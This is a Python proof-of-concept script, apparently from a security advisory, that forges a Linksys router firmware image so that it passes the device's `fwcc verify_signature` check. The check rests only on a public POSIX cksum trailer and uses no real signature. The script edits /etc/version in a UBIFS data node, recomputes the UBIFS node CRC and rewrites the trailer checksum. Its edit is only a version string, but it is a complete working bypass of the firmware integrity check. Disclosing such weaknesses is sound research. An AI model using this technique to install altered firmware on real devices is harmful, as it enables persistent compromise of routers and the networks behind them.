#!/usr/bin/env python3
"""Forge an update image that passes Linksys `fwcc verify_signature` (B10-22).

The only gate on the device is verify_linksys_header() in usr/sbin/fwcc:
  * last 256 bytes start with ".LINKSYS."
  * POSIX cksum over [0, size-256) equals the 8 hex digits at trailer offset 32
There is no signature, so anyone can change any payload byte and recompute the
checksum with the same public algorithm.

Usage:
  forge_image.py <vendor.img> <out.img> [--stale]
                 [--from 1.0.11.208937] [--to 1.0.11.208938]

Default change: /etc/version, which the UBIFS rootfs stores *uncompressed*
(compr_type=0) in its own data node. Three edits, 17 bytes in total:
  [1] payload   : the version string inside that data node
  [2] node CRC  : UBIFS data-node header CRC (Linux crc32(0, node[8:len])) so the
                  rootfs stays consistent for the kernel's UBIFS driver
  [3] trailer   : POSIX cksum of [0, size-256) -> 8 ASCII hex digits
--stale applies [1]+[2] but keeps the vendor checksum (negative control).
"""
import argparse
import binascii
import struct
import sys

UBIFS_MAGIC = b'\x31\x18\x10\x06'      # 0x06101831 little-endian
DATA_NODE_HDR = 48                     # this image: 24 ch + 8 key + 16 data-node fields

TBL = []
for _i in range(256):
    _c = _i << 24
    for _ in range(8):
        _c = ((_c << 1) ^ 0x04C11DB7) if _c & 0x80000000 else (_c << 1)
        _c &= 0xFFFFFFFF
    TBL.append(_c)


def posix_cksum(img, length):
    """Same value as `head -c <length> img | cksum` (POSIX: CRC-32/MPEG-2 over the
    bytes, then the byte count folded in LSB first, then complemented)."""
    crc, tbl = 0, TBL
    for b in img[:length]:
        crc = tbl[(crc >> 24) ^ b] ^ ((crc << 8) & 0xFFFFFFFF)
    n = length
    while n:
        crc = ((crc << 8) & 0xFFFFFFFF) ^ tbl[((crc >> 24) ^ n) & 0xFF]
        n >>= 8
    return crc ^ 0xFFFFFFFF


def ubifs_node_crc(node):
    """Header CRC of a UBIFS node as stored at node[4:8]: crc32(0, node[8:len])."""
    return binascii.crc32(node[8:], 0) ^ 0xFFFFFFFF


def find_version_node(img, old):
    """Return (node_offset, node_len) of the uncompressed UBIFS data node that
    holds the bytes of /etc/version."""
    hits = []
    i = img.find(old)
    while i != -1:
        hits.append(i)
        i = img.find(old, i + 1)
    assert len(hits) == 1, 'expected exactly one raw copy of %r, found %d' % (old, len(hits))
    off = hits[0] - DATA_NODE_HDR
    assert img[off:off + 4] == UBIFS_MAGIC, 'no UBIFS node header before /etc/version'
    nlen = struct.unpack_from('<I', img, off + 16)[0]
    assert img[off + 20] == 1, 'not a UBIFS data node'          # node_type
    assert img[off + 44:off + 46] == b'\0\0', 'node is compressed'  # compr_type = UBIFS_COMPR_NONE
    assert nlen >= DATA_NODE_HDR + len(old), 'node too short (%d)' % nlen   # 62 = 48 + 14 ("/etc/version" + LF)
    assert ubifs_node_crc(img[off:off + nlen]) == struct.unpack_from('<I', img, off + 4)[0], 'vendor node CRC mismatch'
    return off, nlen


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('src')
    ap.add_argument('dst')
    ap.add_argument('--stale', action='store_true', help='keep the vendor trailer checksum (negative control)')
    ap.add_argument('--from', dest='old', default='1.0.11.208937')
    ap.add_argument('--to', dest='new', default='1.0.11.208938')
    a = ap.parse_args()
    assert len(a.old) == len(a.new), 'in-place patch must keep the file size'
    old, new = a.old.encode(), a.new.encode()

    with open(a.src, 'rb') as f:
        img = bytearray(f.read())
    size = len(img)
    body = size - 256
    trailer = bytes(img[body:])
    print('vendor image : %d bytes, trailer[0:64]=%r' % (size, trailer[:64]))
    assert trailer[:9] == b'.LINKSYS.', 'not a .LINKSYS. image'

    node, nlen = find_version_node(img, old)
    data = node + DATA_NODE_HDR
    img[data:data + len(new)] = new
    print('[1] payload   : /etc/version data node @0x%x (len %d): %r -> %r'
          % (node, nlen, old, new))
    crc_node = ubifs_node_crc(img[node:node + nlen])
    print('[2] node CRC  : 0x%08x -> 0x%08x (UBIFS data-node header @0x%x)'
          % (struct.unpack_from('<I', img, node + 4)[0], crc_node, node + 4))
    struct.pack_into('<I', img, node + 4, crc_node)

    old_ck = trailer[32:40].decode()
    if a.stale:
        print('[3] trailer   : checksum LEFT STALE (%s) - negative control' % old_ck)
        new_ck = old_ck
    else:
        crc = posix_cksum(img, body)
        new_ck = '%08X' % crc
        img[body + 32:body + 40] = new_ck.encode()
        print('[3] trailer   : POSIX cksum of first %d bytes = %d -> %s (vendor: %s)' % (body, crc, new_ck, old_ck))
    assert len(img) == size

    with open(a.dst, 'wb') as f:
        f.write(img)
    with open(a.src, 'rb') as f:
        orig = f.read()
    changed = []
    for off in range(0, size, 1 << 20):
        if bytes(img[off:off + (1 << 20)]) != orig[off:off + (1 << 20)]:
            changed += [off + i for i in range(min(1 << 20, size - off)) if img[off + i] != orig[off + i]]
    print('[4] written   : %s - %d bytes differ from the vendor image: 0x%x-0x%x (node CRC), '
          '0x%x-0x%x (/etc/version)%s' % (a.dst, len(changed), node + 4, node + 7, data, data + len(new) - 1,
                                          '' if a.stale else ', 0x%x-0x%x (trailer cksum)' % (body + 32, body + 39)))
    expect = set(range(node + 4, node + 8)) | {data + i for i in range(len(new)) if new[i] != old[i]}
    if not a.stale:
        expect |= {body + 32 + i for i in range(8) if new_ck[i] != old_ck[i]}
    assert set(changed) == expect, 'unexpected extra edits'


if __name__ == '__main__':
    sys.exit(main())
